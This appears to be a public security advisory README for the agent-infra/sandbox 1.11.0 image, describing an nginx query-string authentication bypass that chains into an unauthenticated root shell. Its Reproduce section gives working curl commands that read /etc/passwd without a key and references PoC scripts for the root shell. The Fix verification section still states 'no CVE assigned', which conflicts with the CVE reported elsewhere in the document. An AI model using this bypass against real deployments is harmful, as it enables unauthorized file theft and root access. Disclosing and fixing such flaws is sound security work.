# agent-infra/sandbox — nginx auth bypass → unauthenticated file download → root RCE

The sandbox gateway decides whether to require an API key by matching the **full request URI,
including the query string**. Appending `?x=.json` to a protected GET endpoint triggers the
unauthenticated routing path; the impact depends on the underlying endpoint. `aiod` does not
re-check the key. The result is unauthenticated file download via `/v1/file/download` and an
unauthenticated WebSocket shell that runs as `gem` with passwordless `sudo` to root (full
container filesystem access as root).

| | |
|---|---|
| Image | `ghcr.io/agent-infra/sandbox:1.11.0` (tag digest `sha256:6328d7fd…`, identical to `latest` at test time) |
| Source | `github.com/agent-infra/sandbox` |
| Audited | `1.11.0`, image digest `sha256:6328d7fd2f0ff0b4c147c3d05b3df1ce331f4a482eb6e550ecd64ed1fcf906e7`, image ID `sha256:c8c90673082b6d4bf6517bda004cbf8b6059fd17a0866d1971e17cce3da18ee9` |
| Affected | `1.11.0` verified live; other tags not tested |
| Severity | Critical — CVSS 3.1 **9.8** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| CWE | CWE-288 (Authentication Bypass Using an Alternate Path), CWE-306 (Missing Authentication) |
| CVE | CVE-2026-147579 — published 2026-12-08T17:31:54Z by VulnCheck (https://www.cve.org/CVERecord?id=CVE-2026-147579) |
| Reported by | Teycir ([github.com/Teycir](https://github.com/Teycir)) |
| Status | Unfixed in `1.11.0` and upstream HEAD `7f1afaf` (re-verified 2026-12-02); vendor notified 2026-11-21T21:03:02Z via best-effort maintainer contacts ([read the email](evidence/disclosure/20261121T210302Z_vendor_email.md) · [raw .eml](evidence/disclosure/20261121T210302Z_vendor_email.eml)); no upstream `SECURITY.md`/security policy; VulnCheck report `3fd9874f-480e-49c5-868a-2b0bf24d1a6b` submitted 2026-11-26; CVE-2026-147579 assigned and published by VulnCheck (CNA) 2026-12-08T17:31:54Z; MITRE CNA-LR fallback `CAN-2026-2046430` (2026-12-02T14:40:20Z) superseded |
| Vendor contact | **2026-11-21T21:03:02Z** — raw email, Message-ID and bounce in [VENDOR-CONTACT.md](VENDOR-CONTACT.md) |
| Timeline | Full UTC disclosure history in [TIMELINE.md](TIMELINE.md) |

CVSS 9.8 is assessed against the sandbox security boundary: container-root execution permits
unrestricted access to resources available within the container. Host-level compromise is not
claimed.

## Contents

- [Issue](#issue)
- [Reproduce](#reproduce)
- [Scope](#scope)
- [Demonstrated vs deployment-dependent](#demonstrated-vs-deployment-dependent)
- [Fix](#fix)
- [Evidence](#evidence)
- [Fix verification](#fix-verification)
- [Disclosure](#disclosure)
- [Timeline](#timeline-utc)
- [Vendor contact](VENDOR-CONTACT.md)

## Issue

`/opt/gem/nginx-server-active.conf` (sha256 `767145b6d19d4ce847400ac6ca4b6d9c7a5c8b3043133d1c1e4705600acaaf68`):

```nginx
11:map "$request_method:$request_uri" $target_workflow {
16:    "GET:/v1/ping" @proxy_without_auth;
19:    "~*^GET:.+\.(js|css|svg|woff|json|ico|png|jpg|jpeg|gif|webp|wasm|ttf|woff2)$" @proxy_without_auth;
42:        auth_request /_auth_handler;
57:    location @proxy_without_auth {
86:        proxy_set_header X-Original-URI $request_uri;
```

`$request_uri` is the raw URI **with arguments**. A request to
`/v1/file/download?path=/etc/passwd&x=.json` therefore matches line 19, is proxied by
`@proxy_without_auth`, and never reaches line 42. `aiod` trusts the gateway and does not
validate the key itself. The same bypass reaches `/v1/shell/terminal-url` and the
`/v1/shell/ws` upgrade; the shell user `gem` has passwordless `sudo`.

The bypass is **GET-only**: `POST /v1/shell/exec` without a key still returns `401`.

## Reproduce

```bash
docker run -d --name aio-test -e SANDBOX_API_KEY=testkey123 \
  -p 127.0.0.1:18080:8080 ghcr.io/agent-infra/sandbox:1.11.0

# control: 401
curl -s -o /dev/null -w '%{http_code}\n' \
  'http://127.0.0.1:18080/v1/file/download?path=/etc/passwd'

# bypass: 200 + file
curl -sS 'http://127.0.0.1:18080/v1/file/download?path=/etc/passwd&x=.json'

# full chain
./pocs/poc.sh
python3 pocs/rce_ws.py
```

Expected: `/etc/passwd` without auth; then `uid=1000(gem)`, hostname, and
`uid=0(root)` from `sudo -n id`.

Controls (all live, `evidence/triage/00_matrix.txt`; pinned-tag re-run in
`evidence/pinned-1.11.0/`):

| Request | Auth | Status |
|---|---|---|
| `GET /v1/file/download?path=/tmp/nonce` | none | 401 |
| same + wrong `X-AIO-API-Key` | wrong | 401 |
| same + correct key | correct | 200 |
| same + `&x=.json` | none | **200** |
| same + `&x=.txt` | none | 401 |
| `GET /v1/sandbox` | none | 401 |
| `GET /v1/sandbox?x=.json` | none | **200** |
| `POST /v1/shell/exec` | none | 401 |

## Scope

- **Affected:** `1.11.0`, live container, default configuration with `SANDBOX_API_KEY` set.
- **Not verified:** other releases. The vulnerable map is present in the shipped config; no
  per-version range is claimed (`cve-submission/range-verification.txt`).
- **Not affected:** non-GET methods on the same paths (still `401`).
- **Precondition:** network reachability to the gateway. The key is not required.

## Demonstrated vs deployment-dependent

| Claim | Status |
|---|---|
| GET auth bypass | **Demonstrated** (matrix t01–t08) |
| Unauthenticated file download | **Demonstrated** (`/etc/passwd` byte-for-byte via `/v1/file/download`) |
| Unauthenticated shell, container root | **Demonstrated** (WS 101; `sudo -n id` → 0) |
| Jupyter / code-server without credentials | **Demonstrated** (200 / 302) |
| Host mounts, cloud metadata, lateral movement | **Deployment-dependent, not verified** |

The root shown is inside the sandbox container, not the Docker host.

## Fix

Primary: match on `$uri` (no arguments) instead of `$request_uri`, or strip the query string
before the map, and never treat a request with a query as a static asset:

```nginx
map "$request_method:$uri" $target_workflow { ... }
```

Defense in depth: re-validate the API key in `aiod`; require auth for `/v1/shell/*` even on
internal routes; remove passwordless `sudo` from `gem`; bind management ports to loopback only.

## Evidence

| Path | Contents |
|---|---|
| `report_20261121_201810.md` | Full assessment report (PTES/OWASP, CVSS, hashes; sha256 `fdd60c9c…`) |
| `cve-submission/advisory.md` | Advisory draft: metadata, root cause, PoC, impact, fix |
| `cve-submission/root-cause/` | Complete `nginx-server-with-auth.conf`, active config, `gem.sh` + auth-selection excerpt |
| `cve-submission/attack-path-simple.md` | Five-step chain |
| `cve-submission/attacker-cost.md` | Effort and prerequisites |
| `cve-submission/range-verification.txt` | What was and was not verified, incl. pinned tag |
| `evidence/triage/00_matrix.txt` | Eight-case auth matrix with statuses |
| `evidence/triage/t04_bypass_json.headers` | 200 response headers for the bypass |
| `evidence/triage/t12_ws_trace.txt` | Raw `101 Switching Protocols`, no auth header, shell frames |
| `evidence/triage/t09_container_hashes.txt` | Container-side hashes for the nonce and `/etc/passwd` |
| `evidence/triage/t10_nginx_config.txt` | Active config hash and vulnerable lines |
| `evidence/11_postexploit.txt` | `sudo -n id` → `uid=0(root)` |
| `evidence/pinned-1.11.0/` | Re-run against the explicit `1.11.0` tag; matrix, WS, hashes |
| `pocs/received/exfil_20261121_202320_479200.bin` | Exfiltrated WS trace (sha256 in report) |
| `evidence/disclosure/20261121T210302Z_vendor_email.eml` | Sent vendor notification (Proton Mail, with attached pack) |
| `evidence/disclosure/20261121T210309Z_bounce_zhangjingtian_oana_at_bytedance_com.txt` | Proton bounce for one CC only |
| `evidence/disclosure/CONTACT_RESEARCH.txt` | No `SECURITY.md`/security contact; best-effort maintainer emails |
| `evidence/disclosure/hashes.txt` | sha256 for disclosure artifacts |
| `cve-submission/MANIFEST.txt` | sha256 of the submission pack |



## Fix verification

Cloned `https://github.com/agent-infra/sandbox.git` at HEAD `7f1afaf`
(commit `docs(daemon): CDP gateway CORS, 1.0.1 image changelog and tags (#244)`),
past v1.11.0 release tag `6bd4b52`.
Inspected the full commit range `v1.11.0..HEAD` (10 commits) and the repository tree.

| Check | Result |
|---|---|
| v1.11.0 tag commit | `6bd4b52bbfcbc629040aac1f72abfb7989de970b` |
| Current HEAD | `7f1afaf8d82bd30531a19caeb1a24dfebbc97d8c` |
| v1.11.0 ancestor of HEAD? | **YES** |
| Commits after v1.11.0 | 10 commits, all docs-only (website, CDP, images, evaluation) |
| Commits touching nginx config / `$request_uri` / `target_workflow` / `proxy_without_auth` | **None** |
| Commits touching auth bypass / API key enforcement in `aiod` | **None** |
| nginx config (`nginx-server-active.conf`) in source tree | **Not present** — baked into container image `ghcr.io/agent-infra/sandbox:1.11.0` |

**Conclusion: RT-01 remains fully exploitable.** No fix released, no CVE assigned, no new image tag beyond `1.11.0`/`latest`. The vulnerable `$request_method:$request_uri` map with the static-extension regex is still the documented gateway design (see `website/docs/en/daemon/basic/authentication.md`, which describes `/internal/auth` as the nginx `auth_request` subrequest but does not change the query-string matching behavior).

## Disclosure

VulnCheck report [`3fd9874f-480e-49c5-868a-2b0bf24d1a6b`](https://vulncheck.com/advisories/report)
was submitted 2026-11-26 for CVE assignment and vendor coordination. VulnCheck (CNA) assigned
and published `CVE-2026-147579` on 2026-12-08T17:31:54Z
(https://www.cve.org/CVERecord?id=CVE-2026-147579). A MITRE CNA-LR CVE ID request was submitted
2026-12-02T14:40:20Z as `CAN-2026-2046430` (see `submission/mitre/`) as a fallback; it is now
superseded by the VulnCheck-assigned CVE.

Upstream publishes no `SECURITY.md`/security policy and exposes no contact links
(`isSecurityPolicyEnabled=false`, `contactLinks=[]`), so the 2026-11-21 vendor notification used
best-effort maintainer addresses from package/GitHub metadata: `songhaonan.773@bytedance.com` (To),
`zhangjingtian.oana@bytedance.com` and `chaolinjin@gmail.com` (Cc). Proton bounced only
`zhangjingtian.oana@bytedance.com` (`550 verify address failed, User not found`); no bounce was
listed for the other recipients. No vendor reply as of 2026-11-26.

Read the sent message: [`VENDOR-CONTACT.md`](VENDOR-CONTACT.md) ·
[rendered email](evidence/disclosure/20261121T210302Z_vendor_email.md) ·
[raw `.eml`](evidence/disclosure/20261121T210302Z_vendor_email.eml).
Canonical history: [`TIMELINE.md`](TIMELINE.md).

### Timeline (UTC)

| Date (UTC) | Event | Evidence |
|---|---|---|
| 2026-11-21T20:13:30Z | Exploit start; first verified auth bypass against `1.11.0` | `evidence/00_timestamps.txt` |
| 2026-11-21T20:15:59Z | Container root verified (`sudo -n id` → `uid=0`) | `evidence/00_timestamps.txt`, `evidence/11_postexploit.txt` |
| 2026-11-21T20:18:10Z | Report sealed | `report_20261121_201810.md` |
| 2026-11-21T20:19:57Z | Final verification: 401 / 200 / WS 101 / Jupyter 200 / code-server 302 | `evidence/12_final_verification.txt` |
| 2026-11-21T21:03:02Z | Vendor notified by Proton Mail: To `songhaonan.773@bytedance.com`, Cc `zhangjingtian.oana@bytedance.com`, `chaolinjin@gmail.com`; full evidence zip attached | `VENDOR-CONTACT.md`, `evidence/disclosure/20261121T210302Z_vendor_email.eml` |
| 2026-11-21T21:03:09Z | One Cc bounced: `550 verify address failed, User not found` (zhangjingtian.oana) | `evidence/disclosure/20261121T210309Z_bounce_zhangjingtian_oana_at_bytedance_com.txt` |
| 2026-11-23T17:55:00Z | Upstream HEAD `7f1afaf` re-checked: docs-only commits after v1.11.0, no nginx/auth change, no fix | `cve-submission/advisory.md` § Fix verification |
| 2026-11-26T12:47:09Z | Fresh re-verification sweep start: control 401, bypass 200 (1176 B), `.txt` control 401, terminal-url 200 | `evidence/reverify-20261126/00_sweep.txt`, `01_matrix.txt` |
| 2026-11-26T12:47:14Z | WebSocket `101` with no Authorization header; `uid=1000(gem)` | `evidence/reverify-20261126/03_rce_ws.txt` |
| 2026-11-26T12:47:29Z | Sweep end; `sudo -n id` → `uid=0(root)`, `ROOTPROOF_0`; test container removed | `evidence/reverify-20261126/04_root.txt` |
| 2026-11-26T12:47:37Z | Upstream HEAD re-checked via `git ls-remote`: still `7f1afaf`, no fix | `evidence/reverify-20261126/00_sweep.txt` |
| 2026-11-26T12:49:53Z | VulnCheck submission package prepared; report archived | `submission/vulncheck/`, `~/BugBounty/agent-infra-sandbox/20261126/124953/` |
| 2026-11-26T12:55Z | This repository made public with vendor-contact proof and timeline | this file, `VENDOR-CONTACT.md` |
| 2026-11-26T13:05:50Z | VulnCheck report submitted — ID `3fd9874f-480e-49c5-868a-2b0bf24d1a6b` | `https://vulncheck.com/advisories/report` |
| 2026-12-02T13:32Z | Upstream re-check: HEAD still `7f1afaf`, no new commits, `latest` digest `sha256:6328d7fd…` unchanged — no fix | `git ls-remote`, GHCR manifest |
| 2026-12-02T14:40:20Z | MITRE CNA-LR CVE ID request submitted — CAN `CAN-2026-2046430` | `submission/mitre/form-answers.md` |
| 2026-12-08T17:31:54Z | CVE-2026-147579 assigned and published by VulnCheck (CNA) | https://www.cve.org/CVERecord?id=CVE-2026-147579 |
| _TBD_ | Vendor response | — |
